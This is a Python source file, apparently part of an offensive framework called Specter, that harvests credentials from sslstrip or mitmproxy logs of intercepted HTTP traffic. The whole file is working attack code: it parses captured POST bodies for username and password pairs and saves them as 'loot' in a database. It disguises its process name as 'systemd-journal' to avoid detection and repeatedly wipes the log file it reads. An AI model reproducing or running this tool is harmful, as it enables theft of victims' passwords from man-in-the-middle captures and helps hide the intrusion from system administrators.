#!/usr/bin/env python3
"""
http_cred_harvester.py — HTTP credential harvester for Specter.

Tails a sslstrip / mitmproxy log file and parses intercepted HTTP POST
bodies for username/password pairs.  Matched credentials are written to
the Specter database as Loot entries.

Usage:
    python3 http_cred_harvester.py <log_file_path>

    <log_file_path>  Path to the sslstrip or mitmproxy log file to watch.

The harvester runs in a continuous loop, clearing the log file on each
pass to avoid re-processing old lines.  It looks for field names defined
in packages/definitions/usernamefields.lst and passwordfields.lst.

Stealth: the process title is masked via setproctitle so `ps aux` shows a
benign system name instead of "python3 http_cred_harvester.py".

Authors: r00t0v3rr1d3 & 0sm0s1z
"""
import datetime
import logging
import os
import re
import sys
import time
import urllib.parse
import inspect

# ── Process title masking ─────────────────────────────────────────────────────
try:
    import setproctitle
    setproctitle.setproctitle("systemd-journal")
except ImportError:
    pass

# ── Path setup ────────────────────────────────────────────────────────────────
currentdir = os.path.dirname(os.path.abspath(inspect.getfile(inspect.currentframe())))
packdir    = os.path.dirname(currentdir)
rootdir    = packdir.split("packages")[0]
sys.path.insert(0, rootdir)

from lib.dbmgr import dbmgr

logger = logging.getLogger(__name__)


def _load_field_list(path: str) -> list[str]:
    """
    Load a newline-delimited list of HTTP field names, stripping blanks.

    Args:
        path: Absolute path to the .lst definition file.

    Returns:
        List of field name strings with no empty entries.
    """
    with open(path, "r") as f:
        entries = [line.rstrip("\n") for line in f.readlines()]
    return [e for e in entries if e]


def _parse_source(line: str) -> str:
    """
    Extract the source IP from a log line formatted as "(IP): ...".

    Args:
        line: A single log line.

    Returns:
        IP address string, or "Unknown" if not found.
    """
    match = re.findall(r"\(.*?\):", line)
    if not match:
        return "Unknown"
    inner = match[0].partition("(")[2]
    return inner.partition(")")[0]


def _extract_candidates(line: str, field: str, max_len: int) -> list[str]:
    """
    Extract all URL-encoded values assigned to *field* in the POST body.

    Walks through every occurrence of ``field=<value>&`` or ``field=<value>\n``
    in the line and collects candidates within the length bounds.

    Args:
        line:    A single POST-body log line.
        field:   The form field name to search for.
        max_len: Maximum accepted value length.

    Returns:
        List of decoded candidate strings (may be empty).
    """
    chunks    = []
    remainder = line
    while remainder.find(field) >= 0:
        _, _, remainder = remainder.partition(field)
        chunks.append(remainder)

    candidates = []
    for chunk in chunks:
        # Try "=value&" first, then "=value\n" as fallback
        for pattern in (r"=(.*?)&", r"=(.*?)\n"):
            matches = re.findall(pattern, chunk)
            for m in matches:
                if 2 < len(m) < max_len and m not in ("adtoken", "true"):
                    candidates.append(urllib.parse.unquote(m))
    return candidates


def _reap(source: str, username: str, password: str) -> None:
    """
    Persist a captured credential pair to the Loot table.

    Args:
        source:   Source IP or hostname of the victim.
        username: Captured username string.
        password: Captured password string.
    """
    now     = datetime.datetime.now()
    date    = now.strftime("%d-%m-%Y %H:%M")
    details = f"#{source}#http#credentials#username: {username}; password: {password}"
    dbmgr().log_loot(details, date)
    logger.info("Loot reaped from %s — user=%s", source, username)


def harvest(post_feed: str,
            username_fields: list[str],
            password_fields: list[str]) -> None:
    """
    Main harvest loop — tails *post_feed* and extracts credentials.

    Runs indefinitely until interrupted.  Clears the log file whenever
    EOF is reached to avoid processing duplicate lines on restart.

    Args:
        post_feed:       Path to the log file to watch.
        username_fields: List of form field names that carry usernames.
        password_fields: List of form field names that carry passwords.
    """
    logger.info("Harvesting credentials from: %s", post_feed)

    # Clear the log before starting so we only capture new traffic
    open(post_feed, "w").close()
    log = open(post_feed)

    while True:
        line = log.readline()

        if not line:
            # EOF — clear and wait for more traffic
            open(post_feed, "w").close()
            log.seek(0)
            time.sleep(5)
            continue

        source = _parse_source(line)

        for ufield in username_fields:
            if line.find(ufield) < 0:
                continue

            user_candidates = _extract_candidates(line, ufield, max_len=32)

            # Yahoo-specific: only accept the canonical "username" field
            if "yahoo" in source and ufield != "username":
                user_candidates = []

            if not user_candidates:
                continue

            username = user_candidates[-1]

            for pfield in password_fields:
                if line.find("&" + pfield) < 0:
                    continue

                pass_candidates = _extract_candidates(line, pfield, max_len=46)
                if not pass_candidates:
                    continue

                password = pass_candidates[-1]
                _reap(source, username, password)
                line = ""   # prevent duplicate matches on the same line
                break       # inner password field loop


def main() -> None:
    """Entry point — load field definitions and start the harvest loop."""
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)

    post_feed = sys.argv[1]
    defs_dir  = os.path.join(packdir, "definitions")

    username_fields = _load_field_list(os.path.join(defs_dir, "usernamefields.lst"))
    password_fields = _load_field_list(os.path.join(defs_dir, "passwordfields.lst"))

    if not username_fields:
        logger.error("No username fields loaded — check %s/usernamefields.lst", defs_dir)
        sys.exit(1)
    if not password_fields:
        logger.error("No password fields loaded — check %s/passwordfields.lst", defs_dir)
        sys.exit(1)

    harvest(post_feed, username_fields, password_fields)


if __name__ == "__main__":
    main()
